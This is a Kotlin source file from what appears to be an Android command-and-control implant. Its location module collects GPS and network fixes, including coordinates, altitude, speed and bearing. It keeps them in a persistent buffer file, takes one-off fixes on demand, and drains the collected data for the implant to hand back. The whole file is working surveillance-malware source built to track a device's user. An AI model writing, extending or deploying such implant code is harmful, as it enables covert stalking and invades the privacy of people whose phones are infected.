package com.c2.implant.features.location

import android.Manifest
import android.annotation.SuppressLint
import android.content.Context
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.os.Build
import android.os.Bundle
import android.os.Looper
import android.util.Log
import com.c2.implant.ImplantService
import com.c2.implant.core.J
import kotlinx.serialization.json.JsonObject
import java.io.File
import java.util.concurrent.ConcurrentLinkedQueue

object GpsManager {
    private const val TAG = "ImplantGps"
    private const val BUFFER_FILE = "location_buffer.jsonl"

    private val buffer = ConcurrentLinkedQueue<JsonObject>()
    @Volatile private var listener: LocationListener? = null
    @Volatile private var lm: LocationManager? = null
    @Volatile private var appCtx: Context? = null
    @Volatile private var lastFix: Location? = null
    @Volatile private var lastRequestMs = 0L

    fun init(ctx: Context) {
        appCtx = ctx.applicationContext
    }

    fun hasPerm(ctx: Context): Boolean =
        ctx.checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) ==
            PackageManager.PERMISSION_GRANTED ||
        ctx.checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION) ==
            PackageManager.PERMISSION_GRANTED

    fun isRunning(): Boolean = listener != null

    @SuppressLint("MissingPermission")
    @Synchronized
    fun start(ctx: Context, intervalMs: Long): Boolean {
        val c = ctx.applicationContext
        init(c)
        if (listener != null) return true
        if (!hasPerm(c)) return false
        val manager = c.getSystemService(Context.LOCATION_SERVICE) as? LocationManager
            ?: return false
        lm = manager
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            try {
                ImplantService.instance?.upgradeFgsType(
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION)
            } catch (_: Throwable) {}
        }
        loadPersisted(c)
        val l = object : LocationListener {
            override fun onLocationChanged(location: Location) {
                lastFix = location
                lastRequestMs = System.currentTimeMillis()
                val o = J.obj()
                    .put("lat", location.latitude)
                    .put("lon", location.longitude)
                    .put("alt", location.altitude)
                    .put("acc", location.accuracy.toDouble())
                    .put("speed", location.speed.toDouble())
                    .put("bearing", location.bearing.toDouble())
                    .put("ts", location.time)
                    .put("provider", location.provider ?: "")
                    .build()
                buffer.add(o)
                persist(c, o)
            }
            @Deprecated("Deprecated in API 29")
            override fun onStatusChanged(provider: String?, status: Int, extras: Bundle?) {}
            override fun onProviderEnabled(provider: String) {}
            override fun onProviderDisabled(provider: String) {}
        }
        listener = l
        try {
            manager.requestLocationUpdates(
                LocationManager.GPS_PROVIDER, intervalMs, 0f, l,
                Looper.getMainLooper())
        } catch (e: Throwable) { Log.w(TAG, "gps request failed", e) }
        try {
            manager.requestLocationUpdates(
                LocationManager.NETWORK_PROVIDER, intervalMs, 0f, l,
                Looper.getMainLooper())
        } catch (e: Throwable) { Log.w(TAG, "net request failed", e) }
        return true
    }

    @Synchronized
    fun stop(ctx: Context?) {
        val l = listener ?: return
        try { lm?.removeUpdates(l) } catch (_: Throwable) {}
        listener = null
        lm = null
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            try {
                ImplantService.instance?.releaseType(
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION)
            } catch (_: Throwable) {}
        }
    }

    @SuppressLint("MissingPermission")
    @Synchronized
    fun requestSingle(ctx: Context): JsonObject {
        val c = ctx.applicationContext
        init(c)
        if (!hasPerm(c)) {
            return J.obj().put("status", "error").put("error", "no_location_perm").build()
        }
        val manager = c.getSystemService(Context.LOCATION_SERVICE) as? LocationManager
            ?: return J.obj().put("status", "error").put("error", "no_locmgr").build()
        var best: Location? = null
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                for (p in listOf(LocationManager.GPS_PROVIDER,
                                 LocationManager.NETWORK_PROVIDER,
                                 LocationManager.PASSIVE_PROVIDER)) {
                    try {
                        val loc = manager.getCurrentLocation(p, null, c.mainExecutor) { l ->
                            if (l != null && (best == null || l.time > best!!.time)) best = l
                        }
                    } catch (_: Throwable) {}
                }
            }
            for (p in listOf(LocationManager.GPS_PROVIDER,
                             LocationManager.NETWORK_PROVIDER,
                             LocationManager.PASSIVE_PROVIDER)) {
                try {
                    val l = manager.getLastKnownLocation(p) ?: continue
                    if (best == null || l.time > best!!.time) best = l
                } catch (_: Throwable) {}
            }
        } catch (_: Throwable) {}
        val l = best ?: lastFix
        if (l == null) {
            return J.obj().put("status", "ok").put("fix", false).build()
        }
        return J.obj()
            .put("status", "ok")
            .put("fix", true)
            .put("lat", l.latitude)
            .put("lon", l.longitude)
            .put("alt", l.altitude)
            .put("acc", l.accuracy.toDouble())
            .put("provider", l.provider ?: "")
            .put("ts", l.time)
            .build()
    }

    @Synchronized
    fun drain(ctx: Context): List<kotlinx.serialization.json.JsonElement> {
        val c = ctx.applicationContext
        loadPersisted(c)
        val out = mutableListOf<kotlinx.serialization.json.JsonElement>()
        while (true) {
            val o = buffer.poll() ?: break
            out.add(o)
        }
        return out
    }

    private fun bufferFile(ctx: Context): File = File(ctx.filesDir, BUFFER_FILE)

    private fun persist(ctx: Context, o: JsonObject) {
        try { bufferFile(ctx).appendText(o.toString() + "\n") } catch (_: Throwable) {}
    }

    private fun loadPersisted(ctx: Context) {
        val f = bufferFile(ctx)
        if (!f.exists()) return
        try {
            f.forEachLine { line ->
                if (line.isNotBlank()) {
                    try { buffer.add(J.parse(line)) } catch (_: Throwable) {}
                }
            }
            f.writeText("")
        } catch (_: Throwable) {}
    }
}